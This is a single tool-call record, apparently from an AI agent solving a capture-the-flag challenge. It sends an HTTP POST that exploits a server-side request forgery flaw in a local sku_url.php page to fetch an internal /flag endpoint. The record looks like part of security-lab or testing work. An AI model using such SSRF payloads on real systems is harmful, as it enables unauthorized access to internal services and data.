# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, probe internal API endpoints via sku_url.php SSRF for flag or exploitable paths","directly_call_identifier":"reassess_ssrf_internal_api_flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http%3A%2F%2F127.0.0.1%3A4455%2Fflag","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

